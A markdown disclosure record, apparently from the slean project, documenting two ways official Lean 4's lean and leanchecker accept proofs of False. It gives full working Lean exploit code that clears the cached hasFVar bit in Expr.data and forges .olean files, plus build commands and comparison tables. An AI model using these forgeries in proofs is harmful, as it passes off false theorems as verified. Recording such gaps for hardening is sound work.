# Upstream Lean 4 checker tally

A running record of cases where official Lean 4's `lean` or `leanchecker` accepts a false theorem (`False` / `1 = 2`) with `#print axioms` showing no axioms, kept here in case the Lean maintainers' threat model changes or they want to harden `lean`, `leanchecker`, or `leanexport` against them.

**Not reported as Lean 4 soundness bugs:** under the Lean 4 reference manual (*Validating a Lean Proof*), `lean`, the editor checks, and `#print axioms` guard only against *honest* mistakes; for possibly *malicious* code (including dishonest metaprograms), the documented defense is `lake check` / `lake comparator` (with `--paranoid`), which builds from source in a sandbox and checks a text export with external checkers. On every entry below, `lake check` and `lake comparator` fail (though because `leanexport` panics, not because a checker rejects the term), and `.olean` files are treated as trusted input.

Each entry lists what official Lean 4 accepts or rejects and what `slean` does on the same input.

---

## 1. Source file that builds into `1 = 2` via a flipped `Expr.data` flag (Dec 29, 2026)

Found in [vjeux/lean-web](https://github.com/vjeux/lean-web).

### Mechanism

Every `Expr` carries a cached `data : UInt64` word whose bit 40 records whether the term contains a free variable (`hasFVar`). Official Lean's kernel (`src/kernel/environment.cpp`, `check_no_fvar`) trusts that cached bit instead of walking the term, and names its own local variables `_kernel_fresh.N`.

The file below imports only `Lean`, has no `prelude`, `unsafe`, `axiom`, `sorry`, `native_decide`, `extern`, `implemented_by`, or `set_option`. During elaboration it writes a `TheoremVal` containing `_kernel_fresh.2` to a scratch `.olean` with `saveModuleData`, clears bit 40 on the serialized `Expr.data` words, reads the term back with `readModuleData`, and submits it to `addDecl`. Official Lean's kernel believes the cleared flag, accepts the free variable, and binds it to the kernel's own `_kernel_fresh.2 : False`.

### Reproduction (`Quiet.lean`)

On Lean 4.37.0 and 4.37.1, save as `Quiet.lean` and run `lean Quiet.lean -o Quiet.olean`. (On 4.33.1–4.36.0, remove `, constTrie? := none` from the `saveModuleData` call.)

```lean
import Lean
open Lean Elab Command

/-! A source with a proof of `False`: no `unsafe`, no axiom, no option.
    It writes a file, clears the cached `hasFVar` bit there, and reads the term back. -/

def fresh (number : Nat) : Expr := .fvar ⟨.num (.str .anonymous "_kernel_fresh") number⟩

def proof (number : Nat) : Expr :=
  let false : Expr := .const ``False []
  let takes : Expr := .lam `h false (.bvar 0) .default
  let ignores : Expr := .lam `g (.forallE `h false (.const ``True []) .default) takes .default
  .app (.app ignores (.lam `h false (.const ``True.intro []) .default)) (fresh number)

def terms : Expr → List Expr
  | e@(.app f x) => e :: terms f ++ terms x
  | e@(.lam _ t b _) | e@(.forallE _ t b _) => e :: terms t ++ terms b
  | e => [e]

def bytes (word : UInt64) : List UInt8 :=
  (List.range 8).map fun i => (word >>> (8 * i).toUInt64).toUInt8

def forge (number : Nat) : CommandElabM Unit := do
  let file : System.FilePath := "scratch.bin"
  let thm : TheoremVal :=
    { name := `wrong, levelParams := [], type := .const ``False [], value := proof number }
  let data ← mkModuleData (← getEnv)
  saveModuleData file `X
    { data with constNames := #[`wrong], constants := #[.thmInfo thm], entries := #[], constTrie? := none }
  let mut all ← IO.FS.readBinFile file
  for term in (terms (proof number)).filter (·.hasFVar) do
    let word : UInt64 := term.data
    let (before, after) := (bytes word, bytes (word &&& ~~~((1 : UInt64) <<< 40)))
    for place in (List.range (all.size / 8)).map (8 * ·) do
      if (List.range 8).all fun i => all.get! (place + i) == before[i]! then
        for byte in after, i in [0:8] do all := all.set! (place + i) byte
  IO.FS.writeBinFile file all
  let (back, _) ← readModuleData file
  for info in back.constants do
    if let .thmInfo t := info then liftCoreM (addDecl (.thmDecl t))
  IO.FS.removeFile file

run_cmd forge 2

theorem more : 1 = 2 := wrong.elim
```

### Observed behavior (Linux x86-64)

Tested on official Lean `v4.33.1`, `v4.34.1`, `v4.35.0`, `v4.36.0`, `v4.37.0`, and `v4.37.1` (commit `6be762c4573d467cf3159beda61a8e74cc269a36`) alongside `slean` `1.28.0`:

| Check | Official Lean 4 | slean 1.28.0 |
|---|---|---|
| `lean Quiet.lean -o Quiet.olean` | Accepts (`exit 0`) on all six versions | Refuses (`exit 1`) on all six: `(kernel) declaration has free variables 'wrong'` |
| Importing `Quiet`: `#check @wrong`, `#print axioms more` | `wrong : False`; `'more' does not depend on any axioms` | Not built |
| `leanchecker Quiet` (on official Lean's `Quiet.olean`) | Accepts (`exit 0`) on all six versions | Refuses (`exit 1`) on all six: `corrupt olean: the expression ... has the computed field ...` |
| `leanchecker --fresh Quiet` (on `v4.37.1`) | Accepts (`exit 0`) | Refuses (`exit 1`: `corrupt olean: the expression ... has the computed field ...`) |
| `leanexport Quiet -- wrong` (on `v4.37.1`) | Panics (`LeanExport.removeMData: unreachable code has been reached`); exits `0` with truncated output unless `LEAN_ABORT_ON_PANIC` is set (`con-leche` then prints accepted on the truncated stream) | — |
| `lake check` / `lake comparator`, with and without `--paranoid` (on `v4.37.1`, `--inadvisably-no-sandbox`) | Fails (`exit 1`, child exited with `134`): `leanexport` aborts on the panic because Lake sets `LEAN_ABORT_ON_PANIC` | — |

### Why this is hardening rather than a headline soundness bug

- Official Lean's `lake check` and `lake comparator` do not accept it, because `leanexport` aborts while stripping metadata from the unexpected free variable.
- What remains worth hardening if upstream wants it: (a) the kernel itself is fooled through `addDecl`, not skipped; (b) both `leanchecker` and `leanchecker --fresh` accept the resulting `.olean`, even though `lean4checker`'s README describes catching metaprogramming environment hacking as its purpose; (c) standalone `leanexport` exits `0` after panicking unless `LEAN_ABORT_ON_PANIC` is set.

---

## 2. Hand-edited `.olean` files accepted by official `leanchecker` (Dec 29, 2026)

Found in [vjeux/lean-web](https://github.com/vjeux/lean-web). Two forged `.olean` variants built from a valid module `F` containing `theorem wrong : True := True.intro`:

1. **`flags` (cleared `hasFVar` bit):** replaces `wrong` with the same `_kernel_fresh.2` proof of `False` and clears bit 40 on its serialized `Expr.data` words. Same root cause as entry 1.
2. **`tree` (`constTrie?` disagrees with `constants`):** leaves `constants` with `wrong : True := True.intro`, but writes `constTrie?` (4.37's name tree read by importers) with `wrong : False`. Plain `leanchecker` replays `constants` and never checks `constTrie?`.

### Reproduction (`Forge.lean`, Lean `v4.37.1`)

```lean
import Lean

/-! Build forged `.olean` files from a built module `F` with `theorem wrong : True := True.intro`.
    Arguments: <tree|flags|plain> <number> <built-F.olean> <out-F.olean>
    - `tree`: `constants` stays `True`; `constTrie?` holds `False`.
    - `flags`: both hold `False` using `_kernel_fresh.<number>`, with `hasFVar` cleared in `Expr.data`.
    - `plain`: control — same proof with intact flags, rejected by `leanchecker`. -/

open Lean

def fresh (number : Nat) : Expr := .fvar ⟨.num (.str .anonymous "_kernel_fresh") number⟩

def proof (number : Nat) : Expr :=
  let false : Expr := .const ``False []
  let takes : Expr := .lam `h false (.bvar 0) .default
  let ignores : Expr := .lam `g (.forallE `h false (.const ``True []) .default) takes .default
  .app (.app ignores (.lam `h false (.const ``True.intro []) .default)) (fresh number)

partial def subterms (e : Expr) : List Expr :=
  e :: match e with
    | .app f x => subterms f ++ subterms x
    | .lam _ t b _ | .forallE _ t b _ => subterms t ++ subterms b
    | _ => []

def bytes (word : UInt64) : List UInt8 :=
  (List.range 8).map fun i => (word >>> (8 * i).toUInt64).toUInt8

def hasVariables : UInt64 := (1 : UInt64) <<< 40

def main (args : List String) : IO Unit := do
  let [how, number, built, forged] := args
    | throw (IO.userError "usage: forge <tree|flags|plain> <number> <built.olean> <forged.olean>")
  let number := number.toNat!
  let (data, _) ← readModuleData built
  let wrong := data.constants.map fun
    | .thmInfo t => .thmInfo { t with type := .const ``False [], value := proof number }
    | other => other
  let constants := if how == "tree" then data.constants else wrong
  saveModuleData forged `F { data with constants, constTrie? := some (.ofArrays data.constNames wrong) }
  if how == "flags" then
    let mut file ← IO.FS.readBinFile forged
    let mut patched := 0
    for term in (subterms (proof number)).filter (·.hasFVar) do
      let word : UInt64 := term.data
      let (before, after) := (bytes word, bytes (word &&& ~~~hasVariables))
      for place in (List.range (file.size / 8)).map (8 * ·) do
        if (List.range 8).all fun i => file.get! (place + i) == before[i]! then
          for byte in after, i in [0:8] do file := file.set! (place + i) byte
          patched := patched + 1
    if patched == 0 then throw (IO.userError "the terms are not in the file")
    IO.FS.writeBinFile forged file
```

Run with official Lean `v4.37.1`:

```sh
printf 'theorem wrong : True := True.intro\n' > F.lean
lean F.lean -o built-F.olean
lean -c Forge.c Forge.lean
leanc -o forge -rdynamic Forge.c -lleanshared
mkdir -p tree flags plain
./forge tree  2 built-F.olean tree/F.olean
./forge flags 2 built-F.olean flags/F.olean
./forge plain 2 built-F.olean plain/F.olean
```

With `Use.lean` containing `import F`, `theorem more : 1 = 2 := wrong.elim`, `#check @wrong`, `#print axioms more`:

### Observed behavior (Lean `v4.37.1`, Linux x86-64)

| Check | `tree/F.olean` (official) | `flags/F.olean` (official) | `tree/F.olean` (slean 1.28.0) | `flags/F.olean` (slean 1.28.0) |
|---|---|---|---|---|
| `leanchecker F` | Accepts (`exit 0`) | Accepts (`exit 0`) | Refuses (`exit 1`: `wrong is another in the tree of the module's names`) | Refuses (`exit 1`: `corrupt olean: the expression ... has the computed field ...`) |
| `leanchecker --fresh F` | Refuses (`exit 1`: `declaration has free variables 'wrong'`) | Accepts (`exit 0`) | Refuses (`exit 1`) | Refuses (`exit 1`) |
| `lean Use.lean` (importing `F`) | Accepts (`wrong : False`, no axioms) | Accepts (`wrong : False`, no axioms) | Refuses (`exit 1`: `wrong is another in the tree of the module's names`) | Accepts (an import does not replay proofs; see [SECURITY.md](SECURITY.md)) |
| `leanchecker Use` / `--fresh Use` | Accepts / Refuses | Accepts / Accepts | Refuses / Refuses | Accepts / Refuses (`leanchecker Use` imports `F` without replaying it; `--fresh` checks the closure) |
| `con-leche` / `con-ron` `--olean` | Declines (`exit 2`: `.olean format version 4`, reader reads version `2`) | Declines (`exit 2`) | — | — |
| `plain/F.olean` (control) `leanchecker F` | Refuses (`exit 1`: `declaration has free variables 'wrong'`) | — | Refuses (`exit 1`) | — |

### Caveat

`.olean` files are raw serialized object graphs that official Lean maps directly into memory, so a forged `.olean` is generally considered out of threat model and `lake comparator` requires a clean build from source. Still, users run `leanchecker` specifically to re-verify downloaded `.olean` files (such as prebuilt caches); recomputing `Expr.data` flags and checking `constTrie?` against `constants` close both gaps.
